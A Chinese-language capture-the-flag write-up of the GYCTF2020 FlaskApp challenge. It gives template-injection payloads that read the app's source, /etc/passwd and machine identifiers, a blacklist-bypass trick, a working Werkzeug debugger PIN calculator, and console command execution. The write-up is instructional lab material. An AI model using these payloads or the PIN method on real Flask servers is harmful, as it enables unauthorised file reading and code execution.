---
title: "[GYCTF2020] FlaskApp：SSTI 读源码 + PIN 码计算进调试控制台"
date: 2026-12-10 14:39:00 +0800
categories: [CTF竞赛]
tags: [SSTI, Flask, PIN码, Werkzeug, 调试控制台, GYCTF]
---
{% raw %}


页面有 base64 加/解密，输入 {{7*7}} 被解密成 14，确认存在 SSTI 且有黑名单。用 get_flashed_messages.__globals__["__builtins__"]["open"] 读 /app/app.py 拿到黑名单（没过滤 open），再依次读 /etc/passwd（用户名 flaskweb）、/sys/class/net/eth0/address（MAC）、/etc/machine-id，本地按 Werkzeug 的 PIN 算法算出 228-584-155，进调试控制台 os.popen("ls -la /") 找到 flag 文件后读出。附 PIN 计算脚本和 MAC 十六进制转十进制的踩坑说明，全程 14 张配图。
![image-20261126122118-jvgfuph](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126122118-jvgfuph.png)
查看页面，有一个base的加密和解密，还有一个提示
![image-20261126122205-tqfixql](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126122205-tqfixql.png)
```
<h3>失败乃成功之母！！</h3>
        <!-- PIN --->
```
提示我们需要用到这个pin码
![image-20261126122247-daboykh](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126122247-daboykh.png)
输入`  {{7+7}}`，有一个base64的加密
![image-20261126122359-75ft7wc](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126122359-75ft7wc.png)
放在解密里面，变成14，说明有模板的渲染
随便输入有一个报错的提示页面
![image-20261126122454-b1qkv53](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126122454-b1qkv53.png)
![image-20261126122504-0eae6v5](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126122504-0eae6v5.png)
最下面的就是漏洞的地方
这个路径地址要知道`/app/app.py`
然后就是通过SSTI模板找关键的信息
![image-20261126122621-6yvybq3](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126122621-6yvybq3.png)
解密`{{7*7}}  `有一个报错，有黑名单，那就看看源码
这里选用open
```
{{get_flashed_messages.__globals__["__builtins__"]["open"]("/app/app.py").read()}}
```
base加密
```
e3tnZXRfZmxhc2hlZF9tZXNzYWdlcy5fX2dsb2JhbHNfX1siX19idWlsdGluc19fIl1bIm9wZW4iXSgiL2FwcC9hcHAucHkiKS5yZWFkKCl9fQ==
```
如果非要用到原文
```
{{get_flashed_messages.__globals__["__&#8203;"+"builtins__"]["open"]("/app/app.py").read()}}
```
把 `["__builtins __“]` 换成 `[”__ &#8203;"+"builtins__"]`：
提交，可以查看源码
![image-20261126123413-gqnazib](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126123413-gqnazib.png)
```
def waf(str): black_list = [&#34;flag&#34;,&#34;os&#34;,&#34;system&#34;,&#34;popen&#34;,&#34;import&#34;,&#34;eval&#34;,&#34;chr&#34;,&#34;request&#34;, &#34;subprocess&#34;,&#34;commands&#34;,&#34;socket&#34;,&#34;hex&#34;,&#34;base64&#34;,&#34;*&#34;,&#34;?&#34;]
```
html解密
```
def waf(str): black_list = ["flag","os","system","popen","import","eval","chr","request", "subprocess","commands","socket","hex","base64","*","?"]
```
看到没有过滤open
然后查看用户名
```
{{get_flashed_messages.__globals__["__builtins __"]["open"]("/etc/passwd").read()}}
```
用户名 flaskweb
![image-20261126125359-1o27k65](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126125359-1o27k65.png)
读 MAC 地址
```
{{get_flashed_messages.__globals__["__builtins__"]["open"]("/sys/class/net/eth0/address").read()}}
```
![image-20261126125540-gq8rkyt](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126125540-gq8rkyt.png)
`26:69:97:fd:18:06 `
这就是第二个要素。
处理一下再记：去掉冒号，当成十六进制数转成十进制：
```
269697fd1806 → 42234963367942
```
读 machine-id
```
{{get_flashed_messages.__globals__["__builtins__"]["open"]("/etc/machine-id").read()}}
```
![image-20261126125658-svmeqrc](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126125658-svmeqrc.png)
`1408f836b0ca514d796cbf8960e45fa1`
如果这里返回空、或者报错，说明 `/etc/machine-id` 不存在（Docker 里很常见），改用：
```
/proc/sys/kernel/random/boot_id
```
然后把 `/proc/self/cgroup` 第一行最后一个 `/` 后面的内容拼上去
## 本地算 PIN
```
import hashlib

username   = 'flaskweb'
modname    = 'flask.app'
appname    = 'Flask'
modfile    = '/usr/local/lib/python3.7/site-packages/flask/app.py'
mac_hex    = '26:69:97:fd:18:06'
machine_id = '1408f836b0ca514d796cbf8960e45fa1'

mac_int = str(int(mac_hex.replace(':', ''), 16))   # MAC 必须转十进制

h = hashlib.md5()                                   # 老版本用 md5，新版用 sha1
for bit in [username, modname, appname, modfile, mac_int, machine_id]:
    if bit:
        h.update(bit.encode('utf-8'))
h.update(b'cookiesalt')
h.update(b'pinsalt')

num = ('%09d' % int(h.hexdigest(), 16))[:9]
print(num[0:3] + '-' + num[3:6] + '-' + num[6:9])
```
## 唯一会变的一个词
```
h = hashlib.md5()      # Werkzeug < 2.1
h = hashlib.sha1()     # Werkzeug >= 2.1
```
![image-20261126130103-umnbtff](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126130103-umnbtff.png)
得到pin码
`228-584-155`
上面说的那个16进制转10进制
三种填法，只有两种是对的
| 填法 | `mac_int` 实际值 | 算出的 PIN |
| --- | --- | --- |
| A. 填 `'26:69:97:fd:18:06'`，保留转换行 | `42234963367942` | 228-584-155 ✅ |
| B. 填 `'42234963367942'`，保留转换行 | `18616146567002434` | `240-947-119` ❌ |
| C. 填 `'42234963367942'`，删掉转换行 | `42234963367942` | 228-584-155 ✅ |
A 和 C 都对，因为最终喂进哈希的都是 `42234963367942`。
![image-20261126130251-jpi5i3h](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126130251-jpi5i3h.png)
输入pin码得到控制台的使用
```
print(__import__("os").popen("ls -la /").read())
```
![image-20261126130422-vglq2kh](https://toxic1-sudo.github.io/assets/posts/gyctf2020-flaskapp-pin/image-20261126130422-vglq2kh.png)
找到flag
```
print(open("/this_is_the_flag.txt").read())
```

{% endraw %}
